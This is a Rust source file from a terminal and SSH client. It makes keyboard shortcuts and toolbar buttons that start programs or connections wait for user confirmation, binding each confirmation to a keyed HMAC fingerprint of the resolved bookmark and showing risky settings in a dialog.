//! First-use confirmation for keyboard shortcuts that do more than change the window.
//!
//! A stored keybinding can come from an imported settings file, so a binding for an action
//! whose kind is marked `external` in [`crate::actions::KINDS`] (today `open_bookmark`, which can
//! start a local program or connect to a host) does not run from the keyboard until the user has
//! confirmed that binding once. A confirmation is a record of three things:
//!
//! * the chord,
//! * the action's text form (which carries the bookmark id), and
//! * a fingerprint of the **resolved connection**: the target bookmark's whole session and every
//!   bookmark it reaches through jump hosts (`JumpHost::Bookmark`), recursively, so overwriting a
//!   jump-host bookmark (or its proxy command) asks again just as editing the target does.
//!
//! The fingerprint is an HMAC-SHA-256 ([`TrustKey`]) over a canonical serialisation of the
//! [`Resolved`] connection. The key is random, machine-local and lives in the file
//! [`KEY_FILE`] of the data directory (owner-only permissions through the platform seam). It is
//! not a setting, so it is never exported, imported or synced; without it an imported file
//! cannot forge a record. A record made under the earlier unkeyed fingerprint has another shape
//! and is never honoured (the user is asked again).
//!
//! What the user is shown ([`Resolved::lines`]) is built from the same [`Resolved`] value as
//! what is fingerprinted ([`Resolved::canonical`]), so the saved bookmarks the dialog describes
//! are the ones that were confirmed. A connection is prepared from that same value
//! ([`Resolved::lookup`]), so what runs is what was fingerprinted.
//!
//! Two things are shown but **not fingerprinted**. The first is what the user's own ssh_config
//! adds to an alias host (`ProxyCommand`, `ProxyJump`, `HostName`, `User`, `IdentityFile`; see
//! [`Resolved::lines_with`]): that file is machine-local and never imported, so an import cannot
//! change it, and editing it does not ask again. The second is that for a jump bookmark only
//! what a hop uses is shown (its destination, proxy, keys and agent), not its environment,
//! start-up input or forwards, which a hop never runs (they are still fingerprinted).
//!
//! The records live in the machine-local setting [`SETTING_KEY`]. It is a key of the store's
//! free-form `extra` map and is not in `PORTABLE_SETTINGS`, so it is neither exported nor
//! imported, and it needs no schema change. A binding the user makes in Settings counts as
//! confirmed (the record is written with the binding). Records of bindings that no longer exist
//! are dropped whenever keybindings are loaded or written ([`apply`]).
//!
//! A binding for `run_quick_command` is confirmed against a fingerprint of the command's id and
//! content ([`TrustKey::quick_command_fingerprint`]): editing the text, or an import that changes
//! it, asks again. The dialog shows the whole text (`quick_run::detail_lines`).
//!
//! # Marking new actions
//!
//! Any future action that sends text to a session, runs a snippet, opens a URL or starts
//! anything must be marked `external` in [`crate::actions::KINDS`]. A test
//! (`every_action_kind_has_an_explicit_external_decision` in `actions.rs`) matches every
//! [`Action`] variant exhaustively and fails to build or run until the new kind is classified.

use crate::actions::{Action, Chord, Keymap};
use hmac::{Hmac, KeyInit, Mac};
use nekoterm_core::ssh::{Proxy as CoreProxy, SshConfig};
use nekoterm_store::model::{JumpHost, PortForward, Proxy, SshSession};
use nekoterm_store::{AppSettings, Bookmark, Session};
use std::collections::HashSet;
use std::path::Path;

/// The machine-local setting holding the confirmation records (a JSON array of strings).
pub const SETTING_KEY: &str = "ui.confirmed_bindings";
/// Most records kept; the oldest go first.
pub const MAX_RECORDS: usize = 1024;
/// The file of the data directory that holds the fingerprint key (64 hex digits).
pub const KEY_FILE: &str = "binding-trust.key";
/// Prefix of a keyed fingerprint. Anything else (the old unkeyed form) never matches.
const FP_PREFIX: &str = "h2:";
/// Deepest chain of jump bookmarks that is followed.
pub const MAX_DEPTH: usize = 16;
/// Longest value shown on one line of the dialog; the rest is counted, not dropped silently.
pub const LINE_CAP: usize = 300;

/// The secret that keys the fingerprints.
pub struct TrustKey(zeroize::Zeroizing<[u8; 32]>);

impl TrustKey {
    /// A key that lives in memory only: records made with it never match in the next run (the
    /// user is asked again). Used when the data directory cannot hold the file, and by tests.
    pub fn ephemeral() -> TrustKey {
        let mut b = [0u8; 32];
        match nekoterm_store::util::random_bytes::<32>() {
            Ok(r) => b = r,
            Err(_) => {
                // No random source: a clock-derived key still never matches a record of an
                // earlier run, which is all an ephemeral key needs.
                let t = std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_nanos())
                    .unwrap_or(0);
                b[..16].copy_from_slice(&t.to_le_bytes());
            }
        }
        TrustKey(zeroize::Zeroizing::new(b))
    }

    /// The key of the data directory `dir`, created (owner-only) when missing or damaged.
    ///
    /// The key is written whole to a temporary file in the same directory (owner-only, synced)
    /// and published with a hard link, which fails when the name exists: the key file is never
    /// seen empty or half written, and of two instances starting together the loser reads the
    /// winner's file. A file counts as damaged only when it still has the wrong length after a
    /// short retry (3 tries, 50 ms apart); then it is replaced.
    pub fn load_or_create(dir: &Path) -> std::io::Result<TrustKey> {
        let path = dir.join(KEY_FILE);
        for attempt in 0..2 {
            let (found, damaged) = Self::read_retry(&path);
            if let Some(k) = found {
                return Ok(k);
            }
            // Only a file seen with the wrong length is removed: one that is merely missing
            // may have been published by another instance a moment ago.
            if attempt == 0 && damaged {
                let _ = std::fs::remove_file(&path);
            }
            let key = Self::ephemeral();
            match Self::publish(dir, &path, &key) {
                Ok(()) => return Ok(key),
                // Someone else published first: read theirs on the next pass.
                Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => continue,
                Err(e) => return Err(e),
            }
        }
        Self::read_retry(&path).0.ok_or_else(|| {
            std::io::Error::new(std::io::ErrorKind::InvalidData, "the key file is damaged")
        })
    }

    /// The key in `path`, and whether the file exists but is damaged (wrong length after 3 tries).
    fn read_retry(path: &Path) -> (Option<TrustKey>, bool) {
        for i in 0..3 {
            if let Some(k) = Self::read(path) {
                return (Some(k), false);
            }
            if !path.exists() {
                return (None, false);
            }
            if i < 2 {
                std::thread::sleep(std::time::Duration::from_millis(50));
            }
        }
        (None, true)
    }

    /// Write `key` to a temporary file and link it to `path`; `AlreadyExists` when `path` exists.
    fn publish(dir: &Path, path: &Path, key: &TrustKey) -> std::io::Result<()> {
        use std::io::Write;
        let hex: String = key.0.iter().map(|b| format!("{b:02x}")).collect();
        let nonce: u64 = nekoterm_store::util::random_bytes::<8>()
            .map(u64::from_le_bytes)
            .unwrap_or_else(|_| u64::from(std::process::id()));
        let tmp = dir.join(format!("{KEY_FILE}.{}.{nonce:x}.tmp", std::process::id()));
        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create_new(true);
        nekoterm_core::platform::private_file(&mut opts);
        let mut f = opts.open(&tmp)?;
        let written = (|| {
            nekoterm_core::platform::restrict_file(&tmp)?;
            f.write_all(hex.as_bytes())?;
            f.sync_all()
        })();
        drop(f);
        let linked = written.and_then(|()| std::fs::hard_link(&tmp, path));
        let _ = std::fs::remove_file(&tmp);
        linked
    }

    fn read(path: &Path) -> Option<TrustKey> {
        let s = std::fs::read_to_string(path).ok()?;
        let s = s.trim();
        if s.len() != 64 {
            return None;
        }
        let mut out = [0u8; 32];
        for (i, b) in out.iter_mut().enumerate() {
            *b = u8::from_str_radix(s.get(i * 2..i * 2 + 2)?, 16).ok()?;
        }
        Some(TrustKey(zeroize::Zeroizing::new(out)))
    }

    /// The keyed fingerprint of a quick command's content (`content` is the store's own
    /// fingerprint of its text and Enter flag) for the command `id`. A binding that runs a quick
    /// command is confirmed against this, so editing the text asks again.
    pub fn quick_command_fingerprint(&self, id: &str, content: &str) -> String {
        let Ok(mut m) = <Hmac<sha2::Sha256> as KeyInit>::new_from_slice(&self.0[..]) else {
            return "h2:invalid".into();
        };
        m.update(b"nekoterm-binding-trust-v2\0quick-command\0");
        m.update(id.as_bytes());
        m.update(b"\0");
        m.update(content.as_bytes());
        let tag = m.finalize().into_bytes();
        let hex: String = tag.iter().map(|b| format!("{b:02x}")).collect();
        format!("{FP_PREFIX}{hex}")
    }

    /// Keyed fingerprint of a saved layout's content (`content` is the store's own
    /// fingerprint of its normalized tree) for the layout `id`.
    pub fn layout_fingerprint(&self, id: &str, content: &str) -> String {
        let Ok(mut m) = <Hmac<sha2::Sha256> as KeyInit>::new_from_slice(&self.0[..]) else {
            return "h2:invalid".into();
        };
        m.update(b"nekoterm-binding-trust-v2\0layout\0");
        m.update(id.as_bytes());
        m.update(b"\0");
        m.update(content.as_bytes());
        let tag = m.finalize().into_bytes();
        let hex: String = tag.iter().map(|b| format!("{b:02x}")).collect();
        format!("{FP_PREFIX}{hex}")
    }

    /// A keyed tag (hex) over `data`, separated from every other use of the key by `domain`.
    pub fn mac(&self, domain: &[u8], data: &[u8]) -> String {
        let Ok(mut m) = <Hmac<sha2::Sha256> as KeyInit>::new_from_slice(&self.0[..]) else {
            // A 32-byte key is always accepted; an unreachable arm whose tag never matches.
            return "invalid".into();
        };
        m.update(domain);
        m.update(data);
        let tag = m.finalize().into_bytes();
        tag.iter().map(|b| format!("{b:02x}")).collect()
    }

    /// The keyed fingerprint of `r`.
    pub fn fingerprint(&self, r: &Resolved) -> String {
        let Ok(mut m) = <Hmac<sha2::Sha256> as KeyInit>::new_from_slice(&self.0[..]) else {
            // A 32-byte key is always accepted; an unreachable arm that never matches a record.
            return "h2:invalid".into();
        };
        m.update(b"nekoterm-binding-trust-v2\0");
        m.update(r.canonical().as_bytes());
        let tag = m.finalize().into_bytes();
        let hex: String = tag.iter().map(|b| format!("{b:02x}")).collect();
        format!("{FP_PREFIX}{hex}")
    }

    /// Keyed fingerprint for a fixed-meaning external action (e.g. `ToggleBroadcast`), carrying
    /// the `h2:` prefix so `binding_trust::apply` retains it and imported settings cannot forge it.
    pub fn fixed_fingerprint(&self, word: &str) -> String {
        format!(
            "{FP_PREFIX}{}",
            self.mac(b"nekoterm-binding-trust-v2-fixed\0", word.as_bytes())
        )
    }

    /// Keyed fingerprint for an `Action::SendText` payload (`text` and `enter`).
    pub fn send_text_fingerprint(&self, text: &str, enter: bool) -> String {
        let Ok(mut m) = <Hmac<sha2::Sha256> as KeyInit>::new_from_slice(&self.0[..]) else {
            return "h2:invalid".into();
        };
        m.update(b"nekoterm-binding-trust-v2\0send-text\0");
        m.update(&[u8::from(enter)]);
        m.update(text.as_bytes());
        let tag = m.finalize().into_bytes();
        let hex: String = tag.iter().map(|b| format!("{b:02x}")).collect();
        format!("{FP_PREFIX}{hex}")
    }
}

/// One bookmark of a resolved connection.
#[derive(Clone, Debug)]
pub struct Entry {
    pub id: String,
    /// `None`: the id is referenced but no such bookmark exists.
    pub bookmark: Option<Bookmark>,
}

/// A bookmark together with every bookmark it reaches through jump hosts, as they were read
/// once. The first entry is the target.
#[derive(Clone, Debug)]
pub struct Resolved {
    pub entries: Vec<Entry>,
    /// A chain deeper than [`MAX_DEPTH`] was not followed.
    pub truncated: bool,
}

/// Read `target` and the bookmarks of its jump hosts (recursively) through `lookup`. A cycle or
/// a bookmark that is referenced twice appears once; the depth is capped at [`MAX_DEPTH`].
pub fn resolve(target: &Bookmark, lookup: &dyn Fn(&str) -> Option<Bookmark>) -> Resolved {
    let mut r = Resolved {
        entries: vec![Entry {
            id: target.id.clone(),
            bookmark: Some(target.clone()),
        }],
        truncated: false,
    };
    let mut seen: HashSet<String> = HashSet::from([target.id.clone()]);
    walk(target, 0, lookup, &mut r, &mut seen);
    r
}

fn walk(
    b: &Bookmark,
    depth: usize,
    lookup: &dyn Fn(&str) -> Option<Bookmark>,
    out: &mut Resolved,
    seen: &mut HashSet<String>,
) {
    let Session::Ssh(s) = &b.session else { return };
    for j in &s.jump_chain {
        let JumpHost::Bookmark { bookmark_id } = j else {
            continue;
        };
        if !seen.insert(bookmark_id.clone()) {
            continue;
        }
        if depth >= MAX_DEPTH {
            out.truncated = true;
            continue;
        }
        match lookup(bookmark_id) {
            Some(jb) => {
                out.entries.push(Entry {
                    id: bookmark_id.clone(),
                    bookmark: Some(jb.clone()),
                });
                walk(&jb, depth + 1, lookup, out, seen);
            }
            None => out.entries.push(Entry {
                id: bookmark_id.clone(),
                bookmark: None,
            }),
        }
    }
}

/// `v` as JSON with every object's keys in sorted order, so the text does not depend on how a
/// map was built.
fn canon(v: &serde_json::Value, out: &mut String) {
    use serde_json::Value;
    match v {
        Value::Object(m) => {
            let mut keys: Vec<&String> = m.keys().collect();
            keys.sort();
            out.push('{');
            for (i, k) in keys.into_iter().enumerate() {
                if i > 0 {
                    out.push(',');
                }
                out.push_str(&serde_json::to_string(k).unwrap_or_default());
                out.push(':');
                if let Some(x) = m.get(k) {
                    canon(x, out);
                }
            }
            out.push('}');
        }
        Value::Array(a) => {
            out.push('[');
            for (i, x) in a.iter().enumerate() {
                if i > 0 {
                    out.push(',');
                }
                canon(x, out);
            }
            out.push(']');
        }
        other => out.push_str(&other.to_string()),
    }
}

impl Resolved {
    /// The target bookmark.
    pub fn target(&self) -> Option<&Bookmark> {
        self.entries.first().and_then(|e| e.bookmark.as_ref())
    }

    /// The bookmark `id` as this resolution read it (what a connection must be planned from).
    pub fn lookup(&self, id: &str) -> Option<Bookmark> {
        self.entries
            .iter()
            .find(|e| e.id == id)
            .and_then(|e| e.bookmark.clone())
    }

    /// The canonical text that is fingerprinted: every entry's id and whole session, in order.
    pub fn canonical(&self) -> String {
        let mut items = Vec::new();
        for e in &self.entries {
            let v = match &e.bookmark {
                Some(b) => {
                    let mut v = serde_json::json!({
                        "id": e.id,
                        "session": serde_json::to_value(&b.session)
                            .unwrap_or(serde_json::Value::Null),
                    });
                    // Only when there are any: confirmations made without them stay valid.
                    if !b.external_refs.is_empty()
                        && let Some(m) = v.as_object_mut()
                    {
                        m.insert("external".into(), serde_json::json!(b.external_refs));
                    }
                    v
                }
                None => serde_json::json!({ "id": e.id, "missing": true }),
            };
            items.push(v);
        }
        if self.truncated {
            items.push(serde_json::json!({ "truncated": true }));
        }
        let mut out = String::new();
        canon(&serde_json::Value::Array(items), &mut out);
        out
    }

    /// What the user must see before this connection is allowed, dangerous items first, one
    /// item per line (without the ssh_config lines, see [`Resolved::lines_with`]).
    #[cfg(test)]
    pub fn lines(&self) -> Vec<DetailLine> {
        self.lines_with(None)
    }

    /// [`Resolved::lines`], plus what `cfg` (the user's ssh_config) adds to each SSH bookmark's
    /// host, resolved the way connecting resolves it (`mapping::resolve_alias`). Those lines are
    /// shown, not fingerprinted.
    pub fn lines_with(&self, cfg: Option<&SshConfig>) -> Vec<DetailLine> {
        let mut out = Vec::new();
        for (i, e) in self.entries.iter().enumerate() {
            let prefix = if i == 0 {
                String::new()
            } else {
                let t = e
                    .bookmark
                    .as_ref()
                    .map(|b| b.title.as_str())
                    .unwrap_or("(missing)");
                format!("Jump bookmark {}: ", quote(t, 40))
            };
            match &e.bookmark {
                Some(b) => {
                    entry_lines(b, &prefix, i > 0, cfg, &mut out);
                    for (slot, reference) in &b.external_refs {
                        out.push(DetailLine::new(
                            format!("{prefix}External password for {}", quote(slot, 60)),
                            quote(reference, LINE_CAP),
                            false,
                        ));
                    }
                }
                None => out.push(DetailLine::new(
                    format!("{prefix}Bookmark"),
                    format!("{} does not exist", quote(&e.id, 60)),
                    false,
                )),
            }
        }
        if self.truncated {
            out.push(DetailLine::new(
                "Jump chain",
                format!("deeper than {MAX_DEPTH} bookmarks; the rest is not followed"),
                true,
            ));
        }
        // Dangerous items first, wherever they come from (a jump host's proxy command is as
        // dangerous as the target's own); the order within each group is kept.
        let (mut danger, rest): (Vec<_>, Vec<_>) = out.into_iter().partition(|l| l.danger);
        danger.extend(rest);
        danger
    }
}

/// One line of the confirmation dialog.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DetailLine {
    pub label: String,
    /// Already neutralised and capped: safe to draw as it is.
    pub text: String,
    /// A thing that runs code or types text (drawn in the danger colour).
    pub danger: bool,
}

impl DetailLine {
    fn new(label: impl Into<String>, text: impl Into<String>, danger: bool) -> DetailLine {
        DetailLine {
            label: label.into(),
            text: text.into(),
            danger,
        }
    }
}

/// `s` made safe to show on one line, in double quotes: control and bidi characters become
/// visible escapes, a line break is shown as `⏎` and a tab as `⇥`, quotes and backslashes are
/// escaped, and at most `cap` characters of it are shown (a cut ends with `… N more characters`,
/// never silently).
pub fn quote(s: &str, cap: usize) -> String {
    let mut out = String::from("\"");
    let mut chars = s.chars();
    for (shown, c) in chars.by_ref().enumerate() {
        if shown >= cap {
            let rest = 1 + chars.count();
            out.push('"');
            out.push_str(&format!(" \u{2026} {rest} more characters"));
            return out;
        }
        match c {
            '\n' | '\r' | '\u{85}' | '\u{2028}' | '\u{2029}' => out.push('\u{23CE}'),
            '\t' => out.push('\u{21E5}'),
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            c if c.is_control()
                || crate::ui::display::is_hidden_format_char(c)
                || (c.is_whitespace() && c != ' ') =>
            {
                out.push_str(&format!("<U+{:04X}>", c as u32))
            }
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

fn text_set(s: &Option<String>) -> Option<&str> {
    s.as_deref().filter(|s| !s.is_empty())
}

/// What the user's ssh_config adds to the host of `s` (an alias), as lines. ProxyCommand comes
/// first and is dangerous: it runs on this computer.
fn config_lines(s: &SshSession, p: &str, cfg: &SshConfig, out: &mut Vec<DetailLine>) {
    let host = s.host.trim();
    if host.is_empty() {
        return;
    }
    let Ok(r) = crate::connect::mapping::resolve_alias(cfg, host, s.port, &s.username) else {
        return;
    };
    let o = r.options;
    let applies = cfg.has_alias(host)
        || o.target.host != host
        || !o.target.identity_files.is_empty()
        || !o.jumps.is_empty()
        || o.proxy.is_some();
    if !applies {
        return;
    }
    let label = |k: &str| format!("{p}From your ssh_config for {}: {k}", quote(host, 60));
    if let Some(CoreProxy::Command { command, .. }) = &o.proxy {
        out.push(DetailLine::new(
            label("ProxyCommand (runs on this computer)"),
            quote(command, LINE_CAP),
            true,
        ));
    }
    if !o.jumps.is_empty() {
        let hops: Vec<String> = o
            .jumps
            .iter()
            .map(|j| format!("{}@{}:{}", j.user, j.host, j.port))
            .collect();
        out.push(DetailLine::new(
            label("ProxyJump"),
            quote(&hops.join(", "), LINE_CAP),
            false,
        ));
    }
    if o.target.host != host {
        out.push(DetailLine::new(
            label("HostName"),
            quote(&o.target.host, 200),
            false,
        ));
    }
    if s.username.trim().is_empty() && !o.target.user.is_empty() {
        out.push(DetailLine::new(
            label("User"),
            quote(&o.target.user, 100),
            false,
        ));
    }
    if !o.target.identity_files.is_empty() {
        let files: Vec<String> = o
            .target
            .identity_files
            .iter()
            .map(|f| f.display().to_string())
            .collect();
        out.push(DetailLine::new(
            label("IdentityFile"),
            quote(&files.join(", "), LINE_CAP),
            false,
        ));
    }
}

fn entry_lines(
    b: &Bookmark,
    p: &str,
    hop: bool,
    cfg: Option<&SshConfig>,
    out: &mut Vec<DetailLine>,
) {
    let l = |label: &str| format!("{p}{label}");
    match &b.session {
        Session::Ssh(s) => {
            if let Some(cfg) = cfg {
                config_lines(s, p, cfg, out);
            }
            if let Some(Proxy::Command { command }) = &s.proxy {
                out.push(DetailLine::new(
                    l("Proxy command (runs on this computer)"),
                    quote(command, LINE_CAP),
                    true,
                ));
            }
            // A jump hop only carries the connection: what it would type, set or forward is
            // never used, so it is not shown (it is still fingerprinted).
            if !hop {
                if let Some(i) = text_set(&s.startup_input) {
                    out.push(DetailLine::new(
                        l("Typed into the session after login"),
                        quote(i, LINE_CAP),
                        true,
                    ));
                }
                for (k, v) in &s.env {
                    out.push(DetailLine::new(
                        l("Environment variable"),
                        format!("{}={}", quote(k, 60), quote(v, LINE_CAP)),
                        true,
                    ));
                }
                if let Some(d) = text_set(&s.start_directory) {
                    out.push(DetailLine::new(
                        l("Start directory"),
                        quote(d, LINE_CAP),
                        false,
                    ));
                }
                transport_lines(s, &l, out);
                for f in &s.forwards {
                    out.push(DetailLine::new(l("Port forward"), forward_text(f), false));
                }
                match s.x11 {
                    nekoterm_store::model::X11Mode::Off => {}
                    nekoterm_store::model::X11Mode::Restricted => out.push(DetailLine::new(
                        l("X11 forwarding"),
                        "restricted: programs on the host can open windows on this computer",
                        false,
                    )),
                    nekoterm_store::model::X11Mode::Trusted => out.push(DetailLine::new(
                        l("X11 forwarding"),
                        "trusted: programs on the host can read the screen and keystrokes of every X11 application here (asks before the first use for each host)",
                        true,
                    )),
                }
                if s.agent_forwarding {
                    out.push(DetailLine::new(
                        l("SSH agent forwarding"),
                        "forwards your local SSH agent to the host (programs there can use your agent keys; asks before forwarding to a new host)",
                        true,
                    ));
                }
            }
            for j in &s.jump_chain {
                match j {
                    JumpHost::Inline(h) => out.push(DetailLine::new(
                        l("Jump host"),
                        quote(&format!("{}@{}:{}", h.username, h.host, h.port), 200),
                        false,
                    )),
                    JumpHost::Bookmark { bookmark_id } => out.push(DetailLine::new(
                        l("Jump host (saved bookmark)"),
                        quote(bookmark_id, 80),
                        false,
                    )),
                }
            }
            if let Some(px) = &s.proxy
                && !matches!(px, Proxy::Command { .. })
            {
                out.push(DetailLine::new(l("Proxy"), proxy_text(px), false));
            }
            out.push(DetailLine::new(
                l("Connects to"),
                quote(&format!("{}@{}:{}", s.username, s.host, s.port), 200),
                false,
            ));
            if let Some(k) = text_set(&s.key_path) {
                out.push(DetailLine::new(l("Key file"), quote(k, 200), false));
            }
            if let Some(c) = text_set(&s.certificate_path) {
                out.push(DetailLine::new(l("Certificate file"), quote(c, 200), false));
            }
            if s.legacy_algorithms {
                out.push(DetailLine::new(
                    l("Algorithms"),
                    "legacy (old, weaker) algorithms allowed",
                    false,
                ));
            }
            if s.use_agent {
                out.push(DetailLine::new(
                    l("SSH agent"),
                    match text_set(&s.agent_path) {
                        Some(a) => format!("offers its keys to the server, at {}", quote(a, 120)),
                        None => "offers its keys to the server".to_string(),
                    },
                    false,
                ));
            }
        }
        Session::Local(x) => {
            if let Some(i) = text_set(&x.startup_input) {
                out.push(DetailLine::new(
                    l("Typed into the session after it starts"),
                    quote(i, LINE_CAP),
                    true,
                ));
            }
            for (k, v) in &x.env {
                out.push(DetailLine::new(
                    l("Environment variable"),
                    format!("{}={}", quote(k, 60), quote(v, LINE_CAP)),
                    true,
                ));
            }
            match text_set(&x.shell) {
                Some(sh) => out.push(DetailLine::new(l("Program"), quote(sh, LINE_CAP), true)),
                None => out.push(DetailLine::new(l("Program"), "your default shell", false)),
            }
            for (n, a) in x.args.iter().enumerate() {
                out.push(DetailLine::new(
                    l(&format!("Argument {}", n + 1)),
                    quote(a, LINE_CAP),
                    true,
                ));
            }
            if let Some(d) = text_set(&x.start_directory) {
                out.push(DetailLine::new(
                    l("Start directory"),
                    quote(d, LINE_CAP),
                    false,
                ));
            }
        }
        Session::Telnet(t) => {
            out.push(DetailLine::new(
                l("Connects to (telnet, not encrypted)"),
                quote(&format!("{}:{}", t.host, t.port), 200),
                true,
            ));
            if let Some(login) = &t.login {
                out.push(DetailLine::new(
                    l("Logs in as (sends the saved password, unencrypted)"),
                    quote(&login.username, 100),
                    true,
                ));
            }
            for (k, v) in &t.env {
                out.push(DetailLine::new(
                    l("Environment variable (sent to the server)"),
                    format!("{}={}", quote(k, 60), quote(v, LINE_CAP)),
                    true,
                ));
            }
        }
        Session::Serial(x) => {
            out.push(DetailLine::new(
                l("Opens the serial device"),
                format!("{} at {} baud", quote(&x.port, 200), x.baud),
                false,
            ));
        }
        Session::Rdp(r) => {
            let user = if r.username.trim().is_empty() {
                String::new()
            } else if let Some(d) = text_set(&r.domain) {
                format!("{d}\\{}@", r.username)
            } else {
                format!("{}@", r.username)
            };
            out.push(DetailLine::new(
                l("Connects to (RDP)"),
                quote(&format!("{user}{}:{}", r.host, r.port), 200),
                false,
            ));
            if r.view_only {
                out.push(DetailLine::new(l("Mode"), "view-only", false));
            }
            if r.tls_accept_self_signed {
                out.push(DetailLine::new(
                    l("TLS"),
                    "accepts self-signed server certificates",
                    true,
                ));
            }
            if r.clipboard_mode == nekoterm_store::model::RdpClipboardMode::Bidirectional {
                out.push(DetailLine::new(
                    l("Clipboard"),
                    "bidirectional clipboard sync (shares clipboard automatically with the host)",
                    true,
                ));
            }
        }
        Session::Vnc(v) => {
            let user = if v.username.trim().is_empty() {
                String::new()
            } else {
                format!("{}@", v.username)
            };
            out.push(DetailLine::new(
                l("Connects to (VNC)"),
                quote(&format!("{user}{}:{}", v.host, v.port), 200),
                false,
            ));
            if v.view_only {
                out.push(DetailLine::new(l("Mode"), "view-only", false));
            }
        }
        Session::Unknown(_) => out.push(DetailLine::new(
            l("Session"),
            "a kind this version does not know (it will not connect)",
            false,
        )),
    }
    let risks = b.risks();
    if !risks.is_empty() {
        let names: Vec<&str> = risks.iter().map(|r| r.label()).collect();
        out.push(DetailLine::new(l("Flags"), names.join(", "), false));
    }
}

/// What starts the shell when it is not plain SSH, and what the bookmark sets for it.
fn transport_lines(
    s: &nekoterm_store::model::SshSession,
    l: &impl Fn(&str) -> String,
    out: &mut Vec<DetailLine>,
) {
    use nekoterm_store::model::SshTransport;
    let o = &s.transport_options;
    let name = match &s.transport {
        SshTransport::Ssh => return,
        SshTransport::Mosh => "Mosh".to_string(),
        SshTransport::EternalTerminal => "Eternal Terminal".to_string(),
        SshTransport::Unknown(_) => "a kind this version does not know".to_string(),
    };
    out.push(DetailLine::new(l("Session"), name, false));
    if let Some(p) = text_set(&o.server_path) {
        out.push(DetailLine::new(
            l("Program to run on the host"),
            quote(p, LINE_CAP),
            true,
        ));
    }
    if let Some(a) = text_set(&o.session_address) {
        out.push(DetailLine::new(l("Session goes to"), quote(a, 200), true));
    }
}

fn proxy_text(p: &Proxy) -> String {
    match p {
        Proxy::Socks5 {
            host,
            port,
            username,
        } => format!(
            "SOCKS5 {}:{}{}",
            quote(host, 120),
            port,
            username
                .as_deref()
                .map(|u| format!(" as {}", quote(u, 60)))
                .unwrap_or_default()
        ),
        Proxy::Http {
            host,
            port,
            username,
        } => format!(
            "HTTP {}:{}{}",
            quote(host, 120),
            port,
            username
                .as_deref()
                .map(|u| format!(" as {}", quote(u, 60)))
                .unwrap_or_default()
        ),
        Proxy::Command { command } => quote(command, LINE_CAP),
    }
}

fn forward_text(f: &PortForward) -> String {
    let bind = |h: &Option<String>, port: u16| match h {
        Some(h) => format!("{}:{port}", quote(h, 80)),
        None => format!("loopback:{port}"),
    };
    match f {
        PortForward::Local {
            bind_host,
            bind_port,
            dest_host,
            dest_port,
            ..
        } => format!(
            "local, listens on {} and reaches {}:{dest_port} from the server",
            bind(bind_host, *bind_port),
            quote(dest_host, 120)
        ),
        PortForward::Remote {
            bind_host,
            bind_port,
            dest_host,
            dest_port,
            ..
        } => format!(
            "remote, the server listens on {} and reaches {}:{dest_port} from here",
            bind(bind_host, *bind_port),
            quote(dest_host, 120)
        ),
        PortForward::Dynamic {
            bind_host,
            bind_port,
            ..
        } => format!(
            "dynamic SOCKS proxy on {}, connections leave from the server",
            bind(bind_host, *bind_port)
        ),
    }
}

/// What a confirmation is about: the bookmark's title, what it will do, and the fingerprint to
/// bind the confirmation to. Built from one [`Resolved`].
#[derive(Clone, Debug)]
pub struct Trust {
    /// The target's title (untrusted: sanitise before showing).
    pub title: String,
    pub fingerprint: String,
    pub lines: Vec<DetailLine>,
}

impl Trust {
    /// With the user's own ssh_config read from its default place (BLOCKING: call it from a
    /// background job).
    pub fn of(key: &TrustKey, r: &Resolved) -> Trust {
        let cfg = SshConfig::load_default_cached().ok();
        Trust::of_with(key, r, cfg.as_deref())
    }

    /// The fingerprint ignores `cfg`; it only adds lines to what is shown.
    pub fn of_with(key: &TrustKey, r: &Resolved, cfg: Option<&SshConfig>) -> Trust {
        Trust {
            title: r.target().map(|b| b.title.clone()).unwrap_or_default(),
            fingerprint: key.fingerprint(r),
            lines: r.lines_with(cfg),
        }
    }
}

/// The record that says "this chord may run this action for a bookmark that looks like this".
/// `fingerprint` is `"-"` when the bookmark is not known (a record that never matches).
pub fn record(chord: &Chord, action: &Action, fingerprint: &str) -> String {
    format!(
        "{} {} {}",
        chord.to_string_canonical(),
        action.text(),
        fingerprint
    )
}

/// The record that says "this toolbar button may run this external action with this fingerprint".
pub fn toolbar_record(action: &Action, fingerprint: &str) -> String {
    format!("toolbar {} {fingerprint}", action.text())
}

/// The records in the settings (anything that is not a string is ignored).
pub fn records(s: &AppSettings) -> Vec<String> {
    s.extra
        .get(SETTING_KEY)
        .and_then(|v| v.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|x| x.as_str().map(str::to_string))
                .take(MAX_RECORDS)
                .collect()
        })
        .unwrap_or_default()
}

/// Add `add` to the records and drop those whose binding is gone from `s.keybindings` / toolbar
/// (and those made under the earlier unkeyed fingerprint). Returns whether the stored records changed.
pub fn apply(s: &mut AppSettings, add: &[String]) -> bool {
    let before = s.extra.get(SETTING_KEY).cloned();
    let keymap = Keymap::from_overrides(&s.keybindings);
    let toolbar_actions: HashSet<String> = nekoterm_store::toolbar::load_from_settings(s)
        .all_button_actions()
        .into_iter()
        .filter_map(|raw| crate::actions::parse(raw).ok())
        .filter(|a| a.is_external())
        .map(|a| a.text())
        .collect();
    let mut all = records(s);
    for r in add {
        if !all.contains(r) {
            all.push(r.clone());
        }
    }
    all.retain(|r| still_valid(&keymap, &toolbar_actions, r));
    let skip = all.len().saturating_sub(MAX_RECORDS);
    let all: Vec<_> = all.into_iter().skip(skip).collect();
    if all.is_empty() {
        s.extra.remove(SETTING_KEY);
    } else {
        s.extra.insert(SETTING_KEY.into(), serde_json::json!(all));
    }
    s.extra.get(SETTING_KEY).cloned() != before
}

fn still_valid(keymap: &Keymap, toolbar_actions: &HashSet<String>, record: &str) -> bool {
    let mut it = record.splitn(3, ' ');
    let (Some(c), Some(a), Some(fp)) = (it.next(), it.next(), it.next()) else {
        return false;
    };
    if !fp.starts_with(FP_PREFIX) {
        return false;
    }
    if c == "toolbar" {
        return crate::actions::parse(a)
            .ok()
            .is_some_and(|act| act.is_external() && toolbar_actions.contains(&act.text()));
    }
    match (Chord::parse(c), crate::actions::parse(a)) {
        (Some(c), Ok(a)) => keymap.chords(&a).contains(&c),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use nekoterm_store::model::{InlineHost, LocalSession, SshSession};
    use std::collections::BTreeMap;

